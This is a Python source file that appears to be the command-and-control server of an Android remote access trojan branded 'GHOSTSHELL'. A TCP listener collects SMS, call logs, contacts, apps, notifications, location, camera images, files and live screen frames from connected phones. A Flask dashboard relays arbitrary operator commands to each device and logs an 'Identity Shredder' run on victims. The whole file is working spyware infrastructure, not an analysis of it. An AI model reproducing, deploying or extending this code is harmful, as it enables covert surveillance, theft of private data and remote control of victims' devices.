import socket
import json
import threading
import base64
import os
import time
from datetime import datetime
from flask import Flask, request, jsonify, render_template, send_from_directory, Response

app = Flask(__name__)
app.secret_key = 'GHOSTSHELL_SECRET_KEY_999'

clients = {}
server_logs = []
file_transfers = {}
# Dict: cid -> latest JPEG bytes for live stream
stream_frames = {}
lock = threading.Lock()

# Folder initialization
DIRS = ['captured_images', 'device_downloads', 'screen_recordings']
for d in DIRS:
    if not os.path.exists(d):
        os.makedirs(d)


def add_log(msg):
    t = time.strftime("%H:%M:%S")
    formatted = f"[{t}] {msg}"
    print(formatted)
    server_logs.insert(0, formatted)
    if len(server_logs) > 100:
        server_logs.pop()


def secure_filename(name):
    """Basic sanitize for filenames."""
    return "".join(c for c in name if c.isalnum() or c in '._-')


def create_client_data():
    return {
        "sms": [], "calls": [], "apps": [], "notifications": [], "contacts": [],
        "fm": {"path": "/", "files": []}, "gallery": {"page": 0, "files": []},
        "info": {}, "location": {"url": None, "img": None, "status": "idle"},
        "media": {"last_img": None, "last_vid": None, "status": "idle"},
        "msgs": [], "screen": None,
        "streaming": False  # is device currently streaming screen
    }


def handle_tcp_data(raw_line, cid):
    try:
        packet = json.loads(raw_line).get('data', {})
        t = packet.get('type')
        with lock:
            if cid not in clients:
                return
            cd = clients[cid]['data']

            if t == 'DEVICE_INFO':
                cd['info'].update(packet.get('info', {}))
            elif t == 'SMS_LOG':
                cd['sms'] = packet.get('logs', [])
            elif t == 'CALL_LOG':
                cd['calls'] = packet.get('logs', [])
            elif t == 'CONTACT_LIST':
                cd['contacts'] = packet.get('contacts', [])
            elif t == 'APP_LIST':
                cd['apps'] = packet.get('apps', [])
            elif t == 'NOTIFICATION_DATA':
                cd['notifications'].insert(0, packet.get('notification', {}))
            elif t == 'FILE_MANAGER_RESULT':
                cd['fm'].update(packet.get('listing', {}))
            elif t == 'LOCATION_SUCCESS':
                loc = packet.get('data', {}) if isinstance(packet.get('data'), dict) else {"url": packet.get('url')}
                cd['location'].update({"url": loc.get('url'), "img": loc.get('image_url'), "status": "success"})
            elif t == 'RECORD_STATUS':
                cd['media']['status'] = packet.get('status')
            elif t == 'SHRED_COMPLETE':
                add_log(f"CRITICAL: Identity Shredder completed on {cid}")
            elif t == 'SHRED_PENDING':
                add_log(f"ALERT: Identity Shredder initiated on {cid}")
            elif t == 'GALLERY_PAGE_DATA':
                cd['gallery'].update(packet.get('data', packet))

            # ── LIVE SCREEN STREAM FRAME ──────────────────────────────────────
            elif t == 'SCREEN_FRAME':
                # Payload: { "type": "SCREEN_FRAME", "frame": "<base64 jpeg>" }
                frame_b64 = packet.get('frame', '')
                if frame_b64:
                    try:
                        stream_frames[cid] = base64.b64decode(frame_b64)
                        cd['streaming'] = True
                    except Exception:
                        pass

            elif t == 'SCREEN_STREAM_STOPPED':
                cd['streaming'] = False
                stream_frames.pop(cid, None)
                add_log(f"Screen stream stopped: {cid}")

            elif 'CHUNK' in t:
                chunk = packet.get('chunk_data', {})
                fname = chunk.get('filename')
                if fname:
                    file_transfers.setdefault(fname, []).append(chunk.get('chunk'))
            elif 'END' in t:
                fname = packet.get('file')
                if fname and fname in file_transfers:
                    b64_data = "".join(file_transfers.pop(fname))
                    path = os.path.join('captured_images', secure_filename(fname))
                    with open(path, 'wb') as f:
                        f.write(base64.b64decode(b64_data))
                    if t == 'CAMERA_IMAGE_END' or fname.startswith(('back_pic', 'front_pic')):
                        cd['media'].update({"last_img": fname, "status": "done"})
                        add_log(f"IMAGE SAVED: {fname}")
                else:
                    add_log(f"Warning: END received but no data for {fname}")

            if t != 'SCREEN_FRAME':  # don't spam logs with frame packets
                add_log(f"Received {t} from {cid}")

    except Exception as e:
        add_log(f"Error parsing: {e}")


def client_handler(conn, addr):
    cid = f"{addr[0]}:{addr[1]}"
    with lock:
        clients[cid] = {'socket': conn, 'data': create_client_data()}
    add_log(f"Client Connected: {cid}")
    buffer = ""
    try:
        while True:
            chunk = conn.recv(65536).decode('utf-8', errors='ignore')
            if not chunk:
                break
            buffer += chunk
            while '\n' in buffer:
                line, buffer = buffer.split('\n', 1)
                if line.strip():
                    handle_tcp_data(line.strip(), cid)
    except Exception:
        pass
    finally:
        with lock:
            if cid in clients:
                del clients[cid]
            stream_frames.pop(cid, None)
        add_log(f"Client Disconnected: {cid}")
        conn.close()


def tcp_server():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('0.0.0.0', 8888))
    s.listen(20)
    add_log("TCP Engine Active on Port 8888")
    while True:
        c, a = s.accept()
        threading.Thread(target=client_handler, args=(c, a), daemon=True).start()


# ─────────────────────────────────────────────────────────────────────────────
# FLASK ROUTES
# ─────────────────────────────────────────────────────────────────────────────

@app.route('/')
def index():
    return render_template('dashboard.html')


@app.route('/dashboard')
def dashboard():
    return render_template('dashboard.html')


@app.route('/api/status')
def get_status():
    with lock:
        devs = []
        for k, v in clients.items():
            info = v['data']['info']
            devs.append({
                'id': k,
                'model': info.get('Model', '?'),
                'man': info.get('Manufacturer', '?'),
                'ver': info.get('AndroidVersion', '?'),
                'cnt': info.get('Country', 'Unknown'),
                'bat': info.get('Battery', '?'),
                'streaming': v['data'].get('streaming', False)
            })
    return jsonify({"logs": server_logs, "devices": devs})


@app.route('/api/data/<cid>')
def get_data(cid):
    with lock:
        return jsonify(clients[cid]['data'] if cid in clients else {"error": 404})


@app.route('/api/command', methods=['POST'])
def send_cmd():
    r = request.json or {}
    cid, cmd = r.get('client_id'), r.get('cmd')
    with lock:
        if cid in clients:
            try:
                clients[cid]['socket'].sendall(f"{cmd}\n".encode())
                add_log(f"Command Sent to {cid}: {cmd}")
                return jsonify({"status": "ok"})
            except Exception:
                return jsonify({"status": "fail"}), 500
    return jsonify({"status": "not_found"}), 404


@app.route('/captured_images/<path:f>')
def serve_img(f):
    return send_from_directory('captured_images', f)


@app.route('/screen_recordings/<path:f>')
def serve_recording(f):
    return send_from_directory('screen_recordings', f)


# ─── LIVE STREAM ENDPOINTS ───────────────────────────────────────────────────

def _mjpeg_generator(cid):
    """
    Generator that yields MJPEG frames for the given client id.
    Streams at up to ~20 fps. Stops when client disconnects or stream ends.
    """
    boundary = b'--frame'
    while True:
        with lock:
            alive = cid in clients
            frame = stream_frames.get(cid)

        if not alive:
            break

        if frame:
            yield (
                boundary + b'\r\n'
                b'Content-Type: image/jpeg\r\n'
                b'Content-Length: ' + str(len(frame)).encode() + b'\r\n'
                b'\r\n' +
                frame + b'\r\n'
            )
        else:
            # Send a tiny 1x1 black placeholder so browser doesn't time out
            time.sleep(0.1)
            continue

        time.sleep(0.05)  # ~20 fps cap


@app.route('/api/stream/<path:cid>')
def live_stream(cid):
    """MJPEG live stream endpoint for a specific device."""
    return Response(
        _mjpeg_generator(cid),
        mimetype='multipart/x-mixed-replace; boundary=frame'
    )


@app.route('/api/stream_status/<path:cid>')
def stream_status(cid):
    """Returns whether a device is currently streaming."""
    with lock:
        alive = cid in clients
        streaming = clients[cid]['data'].get('streaming', False) if alive else False
        has_frame = cid in stream_frames
    return jsonify({"alive": alive, "streaming": streaming, "has_frame": has_frame})


# ─────────────────────────────────────────────────────────────────────────────

@app.route('/api/upload_voice', methods=['POST'])
def upload_voice():
    f = request.files.get('file')
    if not f:
        return jsonify({"status": "no_file"}), 400
    fname = f"voice_{int(time.time())}.mp3"
    f.save(os.path.join('captured_images', fname))
    add_log(f"Voice uploaded: {fname}")
    return jsonify({"status": "ok", "filename": fname})


@app.route('/api/upload_wallpaper', methods=['POST'])
def upload_wallpaper():
    f = request.files.get('file')
    if not f:
        return jsonify({"status": "no_file"}), 400
    fname = secure_filename(f.filename) or f"upload_{int(time.time())}.jpg"
    f.save(os.path.join('captured_images', fname))
    add_log(f"File uploaded: {fname}")
    return jsonify({"status": "ok", "filename": fname})


if __name__ == '__main__':
    threading.Thread(target=tcp_server, daemon=True).start()
    app.run(host='0.0.0.0', port=int(os.environ.get("PORT", 8080)), threaded=True)
